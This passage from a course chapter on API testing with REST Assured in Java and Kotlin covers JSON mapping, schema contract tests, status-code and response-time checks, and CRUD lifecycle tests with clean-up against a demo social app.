```text
└─ PostMappingSpec
Post(id=101, body=My first RestAssured test #qualiadept, addedBy=Author(username=qa_records, name=QA Records), likesCount=0, edited=false)
   ├─ a created post maps to a data class ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

The last line of the Kotlin test shows an advantage you saw in Session 4: `copy(...)` creates a modified variant of the object, and the generated `equals` compares all the fields. You can easily build the "expected response" from a real response by changing only the field you care about.

### 5.3 The new-field trap: the test that fails although nothing broke

Now a deliberate experiment. We map the `/health` response onto a **strict** record, without `@JsonIgnoreProperties`, with only three fields: `status`, `service`, `database`.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.junit.jupiter.api.Assertions.*;

record Health(String status, String service, String database) {}   // no @JsonIgnoreProperties

class UnknownFieldTest {

    @Test
    void strictRecordBreaksWhenApiAddsAField() {
        Health h = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .accept(ContentType.JSON)
            .get("/health")
            .then().statusCode(200)
            .extract().jsonPath().getObject("data", Health.class);
        assertEquals("healthy", h.status());
    }
}

```

```text
└─ UnknownFieldTest
   ├─ strictRecordBreaksWhenApiAddsAField() ✘ UnrecognizedPropertyException: Unrecognized field "latency_ms" (class Health), not marked as ignorable (3 known properties: [status, service, database])
Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

data class Health(val status: String, val service: String, val database: String)   // strict mapping

class UnknownFieldSpec : FunSpec({
    test("a strict data class breaks when the API adds a field") {
        val h = Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
            get("/health")
        } Then {
            statusCode(200)
        } Extract {
            jsonPath().getObject("data", Health::class.java)
        }
        h.status shouldBe "healthy"
    }
})

```

```text
└─ UnknownFieldSpec
   ├─ a strict data class breaks when the API adds a field ✘ UnrecognizedPropertyException: Unrecognized field "latency_ms" (class Health), not marked as ignorable (3 known properties: [status, service, database])
Tests run: 1, Failures: 1, Errors: 0, Skipped: 0
```

The test fails, although the server is perfectly healthy. The reason: the real response also contains `latency_ms`, `php_version` and `timestamp`, which our object doesn't know. Imagine the real-life scenario: the backend team adds a new, fully compatible field, and the next morning 300 API tests are red.

| Strategy | What it checks | When to choose it |
|---|---|---|
| `@JsonIgnoreProperties(ignoreUnknown = true)` on each class | only the fields you declared | almost always, in functional tests |
| global setting (`FAIL_ON_UNKNOWN_PROPERTIES = false` on the `ObjectMapper`) | the same, for all classes | when you have dozens of model classes |
| strict mapping (the default) | that the response has **nothing extra** | rarely: when you deliberately want to catch any new field (for example, sensitive data exposed by mistake) |
| JSON Schema (Chapter 6) | the shape of the whole response, with explicit rules | contract tests |

#### 🕵️ The Tester's Eye: an extra field can be a security bug

Tolerant mapping doesn't mean ignoring new fields completely. If one day the `/auth/me` response starts containing `password_hash` or `reset_token`, the tolerant tests stay green. Keep at least one contract test (a schema with `additionalProperties: false` for the `user` object, or an explicit check that certain keys do **not** exist) on the endpoints that return personal data.

### 5.4 Jackson, Gson or kotlinx.serialization?

![Fig. 8 — Jackson, Gson or kotlinx.serialization?](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig09_json_libraries.png)

*Fig. 8 — Jackson, Gson or kotlinx.serialization?:*

- **Jackson** is the course's choice, in Java and in Kotlin. REST Assured uses it first if it finds it.
- **Gson** (Google) is common in older projects. It supports records since version 2.10 and ignores unknown fields by default.
- **kotlinx.serialization** is the native Kotlin solution: a compiler plugin generates the code, with no reflection. It is the standard in pure Kotlin projects (for example with Ktor), but REST Assured doesn't use it directly.

So you recognise them in the projects you will join, here is the same deserialisation with Gson and with kotlinx.serialization. These two snippets were not run (the libraries are not available on the execution servers); we checked them against the official documentation.

```java
// Gson: different JSON names are bound with @SerializedName
import com.google.gson.Gson;
import com.google.gson.annotations.SerializedName;

record GsonAuthor(String username, String name) {}
record GsonPost(int id, String body,
                @SerializedName("added_by") GsonAuthor addedBy,
                @SerializedName("likes_count") int likesCount) {}

GsonPost post = new Gson().fromJson(responseJson, GsonPost.class);
```

```kotlin
// kotlinx.serialization: classes must be marked @Serializable (the compiler plugin generates the code)
import kotlinx.serialization.SerialName
import kotlinx.serialization.Serializable
import kotlinx.serialization.json.Json

@Serializable
data class KxAuthor(val username: String, val name: String)

@Serializable
data class KxPost(
    val id: Int,
    val body: String,
    @SerialName("added_by") val addedBy: KxAuthor,
    @SerialName("likes_count") val likesCount: Int,
)

val json = Json { ignoreUnknownKeys = true }      // by default, unknown fields are an error
val post = json.decodeFromString<KxPost>(responseJson)
```

#### ⚔️ Compare Java vs. Kotlin

| Aspect | ☕ Java (record) | 🟣 Kotlin (data class) |
|---|---|---|
| Declaration | `record Post(int id, String body, …) {}` | `data class Post(val id: Int, val body: String, …)` |
| Renaming a field | `@JsonProperty("added_by") Author addedBy` | `@JsonProperty("added_by") val addedBy: Author` |
| What else Jackson needs | nothing (records supported since Jackson 2.12) | `jackson-module-kotlin` on the classpath |
| Fields that may be missing | a reference type (`String`, `Integer`) that can be `null` | a nullable type with a default value: `val imageUrl: String? = null` |
| An "almost identical" object | a new constructor call with all fields | `post.copy(body = "other text")` |

#### 💡 QualiAdept Analogy: "The typed form"

A JSON document is like a freely written letter: you can read it, but you have to look for where it says the amount and where it says the date. An object is like a form with boxes: "Amount:", "Date:". Deserialisation is the clerk who copies the letter into the form. If the letter has an extra paragraph with no box for it, a strict clerk rejects the whole form (an error), and a tolerant one ignores it (`ignoreUnknown`).

#### 🧪 Reflection exercise

The `image_url` field is `null` in posts without an image. How would you declare it in the record and in the data class, so the test fails neither for posts with an image nor for those without? What test would you write to check that, after an image is uploaded, the field is no longer `null`?


---

### ⚡ Mini-Lab Ch. 5: JSON Contract Fields (hasRequiredJsonFields)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch5"
  :title="jvm_s6_ch5_title"
  :description="jvm_s6_ch5_description"
  :initial-java="jvm_s6_ch5_initialJava"
  :initial-kotlin="jvm_s6_ch5_initialKotlin"
  :java-solution="jvm_s6_ch5_javaSolution"
  :kotlin-solution="jvm_s6_ch5_kotlinSolution"
  :hint="jvm_s6_ch5_hint"
  :test-cases="jvm_s6_ch5_tests"
/>

---

## **Chapter 6: Validating the whole response – codes, schema, time and the CRUD cycle ✅**

**🧠 Perspective**

An API response has several "layers" of correctness: the status code, the content of the fields, the shape of the whole document and the time it took to arrive. In the QA Manual (Session 8) you learned the HTTP code families. Here we turn them into data-driven tests, add contract validation with JSON Schema, measure the response time against an SLA and put everything together in a complete CRUD cycle, with clean-up at the end.

### 6.1 Status codes, checked with data

![Fig. 9 — Status codes: what hapifyMe answered and what it means](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig07_status_codes.png)

*Fig. 9 — Status codes: what hapifyMe answered and what it means:*

- **2xx (green):** `200` on reads and updates, `201` on creation.
- **4xx (orange):** the client's mistake: `401` without a token, `403` on someone else's post, `404` on a deleted post, `409` for an e-mail already in use, `422` for invalid fields.
- **5xx (red):** the server's mistake: `503` when the database is degraded (from the documentation).
- **The bottom message:** a good negative test checks both the code and the message.

Registration validation is a perfect example of a parametrised test. hapifyMe returns `422` with an `errors` object, in which every wrong field has its own message. One test, four rows of data:

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class RegisterValidationTest {

    static final String URI = "https://apps.qualiadept.eu", PATH = "/hapifyme/api/v1";

    @ParameterizedTest(name = "{0} invalid -> 422")
    @CsvSource({
        "first_name, A,  Pop,  ana@qualiadept.eu, secret123, First name must be between 2 and 25 characters",
        "last_name,  Ana, P,   ana@qualiadept.eu, secret123, Last name must be between 2 and 25 characters",
        "email,      Ana, Pop, ana-at-qualiadept, secret123, Invalid email address",
        "password,   Ana, Pop, ana@qualiadept.eu, 1234,      Password must be at least 5 characters long"
    })
    void invalidFieldReturns422(String field, String first, String last, String email, String pw, String message) {
        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", first, "last_name", last, "email", email, "password", pw))
        .when().post("/auth/register")
        .then()
            .statusCode(422)
            .body("message", equalTo("Validation failed"))
            .body("errors." + field, equalTo(message));
    }

    @Test
    void duplicateEmailReturns409() {
        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", "Ana", "last_name", "Dublura", "email", "ana@qualiadept.eu", "password", "secret123"))
        .when().post("/auth/register")
        .then()
            .statusCode(409)
            .body("errors.email", equalTo("Email already in use"));
    }
}

```

```text
└─ RegisterValidationTest
   ├─ duplicateEmailReturns409() ✔
   ├─ invalidFieldReturns422()
   │  ├─ first_name invalid -> 422 ✔
   │  ├─ last_name invalid -> 422 ✔
   │  ├─ email invalid -> 422 ✔
   │  ├─ password invalid -> 422 ✔
Tests run: 5, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.datatest.withData
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo

data class InvalidSignup(val field: String, val payload: Map<String, String>, val message: String) {
    override fun toString() = "$field invalid -> 422"
}

private val valid = mapOf("first_name" to "Ana", "last_name" to "Pop", "email" to "ana@qualiadept.eu", "password" to "secret123")

class RegisterValidationSpec : FunSpec({

    context("POST /auth/register validation") {
        withData(
            InvalidSignup("first_name", valid + ("first_name" to "A"), "First name must be between 2 and 25 characters"),
            InvalidSignup("last_name", valid + ("last_name" to "P"), "Last name must be between 2 and 25 characters"),
            InvalidSignup("email", valid + ("email" to "ana-at-qualiadept"), "Invalid email address"),
            InvalidSignup("password", valid + ("password" to "1234"), "Password must be at least 5 characters long"),
        ) { case ->
            Given {
                baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
                body(case.payload)
            } When {
                post("/auth/register")
            } Then {
                statusCode(422)
                body("errors.${case.field}", equalTo(case.message))
            }
        }
    }

    test("duplicate e-mail -> 409") {
        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(valid)
        } When { post("/auth/register") } Then {
            statusCode(409)
            body("errors.email", equalTo("Email already in use"))
        }
    }
})

```

```text
└─ RegisterValidationSpec
   ├─ POST /auth/register validation -- first_name invalid -> 422 ✔
   ├─ POST /auth/register validation -- last_name invalid -> 422 ✔
   ├─ POST /auth/register validation -- email invalid -> 422 ✔
   ├─ POST /auth/register validation -- password invalid -> 422 ✔
   ├─ duplicate e-mail -> 409 ✔
Tests run: 5, Failures: 0, Errors: 0, Skipped: 0
```

Notice how the path in the assertion is built from the data: `"errors." + field` in Java, `"errors.${case.field}"` in Kotlin. Each row checks exactly the field it broke. The chosen values are **boundary values** (QA Manual, Session 5): a 1-character first name when the minimum is 2, a 4-character password when the minimum is 5.

#### 🕵️ The Tester's Eye: 409 tells you an e-mail exists

The `409 – Email already in use` response is functionally correct, but it has a security consequence: anyone can find out whether an e-mail address has an account, by trying to register with it. This is called **user enumeration**. Many applications accept it at registration (otherwise the user wouldn't understand why they can't create their account), but the decision should be a conscious one. We noticed something else in the measured times: a login with a wrong password took 518 ms, a successful one 275 ms. A large and consistent time difference can also leak information. Observations like these go into the test report as "risks to discuss", not as bugs.

### 6.2 JSON Schema: the response contract

Field assertions check **values**. A **JSON Schema** checks the **shape** of the whole response: which fields are required, what type each one has, which values are allowed. It is the equivalent of a written contract between the backend team and those who use the API.

![Fig. 10 — JSON Schema: the response contract](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig10_json_schema.png)

*Fig. 10 — JSON Schema: the response contract:*

- **On the left, the schema:** the required fields (`required`) and their types.
- **Top right, the `POST /posts` response:** it has all the fields, with the right types, so it passes.
- **Bottom right, the `401` error response:** it has no `data`, and `status` is not in the allowed list, so it fails, with two precise messages.

The schema lives in `src/test/resources/schemas/post.json`:

```json
{
  "$schema": "http://json-schema.org/draft-07/schema#",
  "title": "hapifyMe post envelope",
  "type": "object",
  "required": ["success", "status", "data"],
  "properties": {
    "success": { "type": "boolean" },
    "status":  { "type": "integer", "enum": [200, 201] },
    "data": {
      "type": "object",
      "required": ["id", "body", "added_by", "likes_count", "is_edited"],
      "properties": {
        "id":          { "type": "integer" },
        "body":        { "type": "string", "minLength": 1 },
        "added_by": {
          "type": "object",
          "required": ["username", "name"],
          "properties": { "username": { "type": "string" }, "name": { "type": "string" } }
        },
        "image_url":   { "type": ["string", "null"] },
        "likes_count": { "type": "integer" },
        "is_edited":   { "type": "boolean" }
      }
    }
  }
}
```

And the test uses it through `matchesJsonSchemaInClasspath`, from the `json-schema-validator` module:

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static io.restassured.module.jsv.JsonSchemaValidator.matchesJsonSchemaInClasspath;
import static org.junit.jupiter.api.Assertions.*;

class PostSchemaTest {

    @Test
    void createdPostMatchesContract() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Schema",
                         "email", "qa.schema." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().statusCode(201).extract().path("data.token");

        given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token)
            .body(Map.of("body", "Contract testing #qualiadept"))
        .when().post("/posts")
        .then()
            .statusCode(201)
            .body(matchesJsonSchemaInClasspath("schemas/post.json"));
        System.out.println("schemas/post.json: OK");
    }

    @Test
    void errorEnvelopeDoesNotMatchPostContract() {
        AssertionError e = assertThrows(AssertionError.class, () ->
            given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .when().get("/auth/me")
            .then().body(matchesJsonSchemaInClasspath("schemas/post.json")));
        System.out.println(e.getMessage());
    }
}

```

```text
└─ PostSchemaTest
schemas/post.json: OK
   ├─ createdPostMatchesContract() ✔
1 expectation failed.
Response body doesn't match expectation.
Expected: The content to match the given JSON schema.
error: object has missing required properties ([data])
    pointer: ""
error: instance value (401) not found in enum (possible values: [200, 201])
    pointer: "/status"

   ├─ errorEnvelopeDoesNotMatchPostContract() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.assertions.throwables.shouldThrow
import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.string.shouldContain
import io.restassured.http.ContentType
import io.restassured.module.jsv.JsonSchemaValidator.matchesJsonSchemaInClasspath
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

class PostSchemaSpec : FunSpec({

    test("a created post matches the contract") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Schema",
                       "email" to "qa.schema.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(mapOf("body" to "Contract testing #qualiadept"))
        } When {
            post("/posts")
        } Then {
            statusCode(201)
            body(matchesJsonSchemaInClasspath("schemas/post.json"))
        }
        println("schemas/post.json: OK")
    }

    test("the error envelope does not match the post contract") {
        val e = shouldThrow<AssertionError> {
            Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
                get("/auth/me")
            } Then {
                body(matchesJsonSchemaInClasspath("schemas/post.json"))
            }
        }
        e.message shouldContain "missing required properties"
        println(e.message)
    }
})

```

```text
└─ PostSchemaSpec
schemas/post.json: OK
   ├─ a created post matches the contract ✔
1 expectation failed.
Response body doesn't match expectation.
Expected: The content to match the given JSON schema.
error: object has missing required properties ([data])
    pointer: ""
error: instance value (401) not found in enum (possible values: [200, 201])
    pointer: "/status"

   ├─ the error envelope does not match the post contract ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

The second test shows what you get when the contract is broken: the validator tells you exactly what is missing (`missing required properties ([data])`) and where (`pointer: "/status"`). It is an error message you can paste straight into a bug report.

> 💡 Did you know? Schemas don't have to be written by hand. If the API has OpenAPI documentation (hapifyMe has, at `/api/v1/docs`), the response schemas can be extracted from it, and the contract test then checks that the server respects its own documentation. It is one of the most effective tests a tester can write: it catches backend bugs and outdated documentation at the same time.

### 6.3 Response time and the SLA

An **SLA** (Service Level Agreement) is a performance promise: "99% of requests get a response in under 800 ms". A functional API test doesn't replace a performance test (with hundreds of simultaneous users, in JMeter, Gatling or k6), but it can catch gross regressions early: an endpoint that answers in 3 seconds today and in 100 ms yesterday.

![Fig. 11 — Response time and SLA: what we measured on hapifyMe](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig11_response_time.png)

*Fig. 11 — Response time and SLA: what we measured on hapifyMe:*

- **The first request to `/health` took 875 ms:** the connection was "cold" (DNS, TLS, starting the process on the server).
- **The following requests** arrived in 100–275 ms.
- **The login with a wrong password** took 518 ms, almost double a successful one.
- **The bottom message:** don't put the SLA on a single request; measure several and check p90 or the maximum.

![Photo 4 — The stopwatch: an SLA turns "it's fast" into a number you can check](/images/sessions/java-kotlin-for-testing/photos/jk_s6_stopwatch.jpg)

*Photo 4 — The stopwatch: an SLA turns "it's fast" into a number you can check. Source: Ansgar Koreng, Wikimedia Commons, licence CC BY-SA 4.0*

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;
import static org.junit.jupiter.api.Assertions.*;

class ResponseTimeTest {

    static final long SLA_MS = 800L;

    @Test
    void healthAnswersWithinSla() {
        given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
        .when().get("/health")
        .then()
            .statusCode(200)
            .time(lessThanOrEqualTo(SLA_MS));
    }

    @Test
    void tenCallsAllWithinSla() {
        List<Long> times = new ArrayList<>();
        for (int i = 0; i < 10; i++) {
            long ms = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
                .get("/health").time();
            times.add(ms);
        }
        long worst = times.stream().mapToLong(Long::longValue).max().orElseThrow();
        System.out.println("10 calls, worst = " + worst + " ms (SLA " + SLA_MS + " ms)");
        assertFalse(times.isEmpty());
        assertTrue(worst <= SLA_MS, "worst response time " + worst + " ms exceeds SLA");
    }

    @Test
    void failedLoginIsSlowerOnPurpose() {
        // hapifyMe answers a wrong password noticeably slower (518 ms measured vs 275 ms for a good one)
        AssertionError e = assertThrows(AssertionError.class, () ->
            given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
                .contentType(ContentType.JSON)
                .body(Map.of("log_email", "ana@qualiadept.eu", "log_password", "wrong"))
            .when().post("/auth/login")
            .then().statusCode(401).time(lessThanOrEqualTo(300L)));
        System.out.println(e.getMessage());
    }
}

```

```text
└─ ResponseTimeTest
1 expectation failed.
Expected response time was not a value less than or equal to <300>, was 518 milliseconds (518 milliseconds).

   ├─ failedLoginIsSlowerOnPurpose() ✔
   ├─ healthAnswersWithinSla() ✔
10 calls, worst = 120 ms (SLA 800 ms)
   ├─ tenCallsAllWithinSla() ✔
Tests run: 3, Failures: 0, Errors: 0, Skipped: 0
```

In Kotlin we compute the 90th percentile (p90) directly: we sort the ten times and take the value below which 90% of them lie.

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.collections.shouldHaveSize
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.lessThanOrEqualTo

const val SLA_MS = 800L

class ResponseTimeSpec : FunSpec({

    test("health answers within the SLA") {
        Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When {
            get("/health")
        } Then {
            statusCode(200)
            time(lessThanOrEqualTo(SLA_MS))
        }
    }

    test("ten calls: report the 90th percentile") {
        val times = (1..10).map {
            (Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1") } When { get("/health") }).time()
        }
        times shouldHaveSize 10
        val p90 = times.sorted()[(0.9 * times.size).toInt() - 1]
        println("p90 = $p90 ms, max = ${times.max()} ms (SLA $SLA_MS ms)")
        check(p90 <= SLA_MS) { "p90 $p90 ms exceeds SLA" }
    }
})

```

```text
└─ ResponseTimeSpec
   ├─ health answers within the SLA ✔
p90 = 120 ms, max = 120 ms (SLA 800 ms)
   ├─ ten calls: report the 90th percentile ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

The times in these outputs come from the responses recorded live ("warm" requests, of roughly 100–120 ms). On the real server, the first test in the suite may hit exactly the cold 875 ms request and would fail the 800 ms threshold. That is why pipelines send a "warm-up" request before the SLA tests, or check percentiles rather than every single request.

#### 🕵️ The Tester's Eye: time thresholds make tests flaky

A too-strict time threshold turns a good test into a "flaky" one: it fails once a day because of the network, not the application, and the team learns to ignore it. Practical rules: set the threshold at 2–3× the observed average, measure several requests and check a percentile, run the time tests separately (with a `@Tag("sla")` tag) and leave real performance testing to dedicated tools.

### 6.4 The full life cycle: CRUD and the clean-up afterwards

Now we put everything together. A CRUD test checks the whole life of a resource: it creates it (`POST`), reads it (`GET`), updates it (`PUT`), deletes it (`DELETE`) and checks that it no longer exists (`404`).

![Fig. 12 — A post's life cycle (CRUD) and the cleanup afterwards](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig12_crud_lifecycle.png)

*Fig. 12 — A post's life cycle (CRUD) and the clean-up afterwards:*

- **The top row:** the five requests of the cycle, with the codes observed live (`201`, `200`, `200`, `200`, `404`).
- **Bottom left, `@BeforeEach`:** a new user for every test, with a unique e-mail.
- **Bottom right, `@AfterEach`:** deleting the posts that were created, then closing the test account.
- **The bottom message:** a test that leaves data behind breaks your colleagues' tests tomorrow.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import io.restassured.specification.RequestSpecification;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class PostLifecycleTest {

    RequestSpecification api;
    final List<Integer> createdPosts = new ArrayList<>();

    @BeforeEach
    void freshUser() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Crud",
                         "email", "qa.crud." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().statusCode(201).extract().path("data.token");
        api = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token);
    }

    @AfterEach
    void cleanUp() {
        for (int id : createdPosts) {
            int status = given().spec(api).delete("/posts/{id}", id).statusCode();
            System.out.println("  cleanup DELETE /posts/" + id + " -> " + status);
        }
        given().spec(api).post("/users/close-account").then().statusCode(200);
    }

    @Test
    void createReadUpdateDelete() {
        int id = given().spec(api).body(Map.of("body", "Draft #qualiadept"))
            .when().post("/posts")
            .then().statusCode(201).body("data.is_edited", equalTo(false))
            .extract().path("data.id");

        given().spec(api).when().get("/posts/{id}", id)
            .then().statusCode(200).body("data.body", equalTo("Draft #qualiadept"));

        given().spec(api).body(Map.of("body", "Final #qualiadept"))
            .when().put("/posts/{id}", id)
            .then().statusCode(200)
            .body("data.body", equalTo("Final #qualiadept"), "data.is_edited", equalTo(true));

        given().spec(api).when().delete("/posts/{id}", id)
            .then().statusCode(200).body("data.deleted", equalTo(true));

        given().spec(api).when().get("/posts/{id}", id)
            .then().statusCode(404).body("message", equalTo("Post not found or deleted"));
    }

    @Test
    void cannotDeleteSomeoneElsesPost() {
        int mine = given().spec(api).body(Map.of("body", "Mine"))
            .post("/posts").then().statusCode(201).extract().path("data.id");
        createdPosts.add(mine);

        given().spec(api).when().delete("/posts/{id}", 1)
            .then().statusCode(403).body("message", containsString("only delete your own posts"));
    }
}

```

```text
└─ PostLifecycleTest
  cleanup DELETE /posts/101 -> 200
   ├─ cannotDeleteSomeoneElsesPost() ✔
   ├─ createReadUpdateDelete() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import io.restassured.specification.RequestSpecification
import org.hamcrest.Matchers.equalTo

class PostLifecycleSpec : FunSpec({

    lateinit var api: RequestSpecification
    val created = mutableListOf<Int>()

    beforeTest {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Crud",
                       "email" to "qa.crud.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }
        api = Given { baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON); auth().oauth2(token) }
    }

    afterTest {
        created.forEach { id -> println("  cleanup DELETE /posts/$id -> " + (Given { spec(api) } When { delete("/posts/{id}", id) }).statusCode()) }
        created.clear()
        Given { spec(api) } When { post("/users/close-account") } Then { statusCode(200) }
    }

    test("create, read, update, delete") {
        val id: Int = Given { spec(api); body(mapOf("body" to "Draft #qualiadept")) } When { post("/posts") } Then {
            statusCode(201)
        } Extract { path("data.id") }

        Given { spec(api) } When { get("/posts/{id}", id) } Then { statusCode(200); body("data.body", equalTo("Draft #qualiadept")) }
        Given { spec(api); body(mapOf("body" to "Final #qualiadept")) } When { put("/posts/{id}", id) } Then {
            statusCode(200); body("data.is_edited", equalTo(true))
        }
        Given { spec(api) } When { delete("/posts/{id}", id) } Then { statusCode(200) }
        Given { spec(api) } When { get("/posts/{id}", id) } Then { statusCode(404) }
    }

    test("someone else's post -> 403, mine is cleaned up afterwards") {
        created += Given { spec(api); body(mapOf("body" to "Mine")) } When { post("/posts") } Then { statusCode(201) } Extract { path<Int>("data.id") }
        Given { spec(api) } When { delete("/posts/{id}", 1) } Then {
            statusCode(403)
            body("message", equalTo("Forbidden: You can only delete your own posts"))
        }
    }
})

```

```text
└─ PostLifecycleSpec
   ├─ create, read, update, delete ✔
  cleanup DELETE /posts/102 -> 200
   ├─ someone else's post -> 403, mine is cleaned up afterwards ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

A few details that make the difference between a "course" CRUD test and a production one:

- **Path parameters:** `delete("/posts/{id}", id)` replaces `{id}` and encodes it correctly in the URL. Don't build paths by concatenation (`"/posts/" + id`).
- **The `createdPosts` list** remembers everything the test created, so `@AfterEach` can delete it even when the test fails halfway through.
- **The 403 test** tries to delete the post with id `1`, which belongs to another user. The second message observed live, on editing, is just as clear: `Forbidden: You can only edit your own posts`.
- **The difference between the 404 messages:** after deletion, `GET` answers `Post not found or deleted`, and a second `DELETE` answers `Post not found`. These are small API inconsistencies that an attentive tester writes down.

### 6.5 When a test fails: `log().ifValidationFails()`

An API test that fails in CI without showing the request and the response is frustrating. REST Assured can print everything automatically, but **only** when a check fails, so the logs aren't flooded when everything is green. In the example below the expectation is deliberately wrong: we send a text made only of spaces and "expect" `201`.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;

class LoggingDemoTest {

    @Test
    void emptyPostShowsRequestAndResponseOnFailure() {
        String token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Logs",
                         "email", "qa.logs." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register").then().extract().path("data.token");

        given().log().ifValidationFails()
            .baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON).auth().oauth2(token)
            .body(Map.of("body", "   "))
        .when().post("/posts")
        .then().statusCode(201);      // wrong expectation on purpose: the API answers 422
    }
}

```

```text
└─ LoggingDemoTest
Request method:	POST
Request URI:	https://apps.qualiadept.eu/hapifyme/api/v1/posts
Headers:	{Content-Type=application/json, Authorization=Bearer eyJhbGciOiJIUzI1NiJ9.u340n1.sig}
Body:		{"body":"   "}

HTTP 422
{"success":false,"status":422,"message":"Post text or image is required"}

   ├─ emptyPostShowsRequestAndResponseOnFailure() ✘ 1 expectation failed.
Expected status code <201> but was <422>.

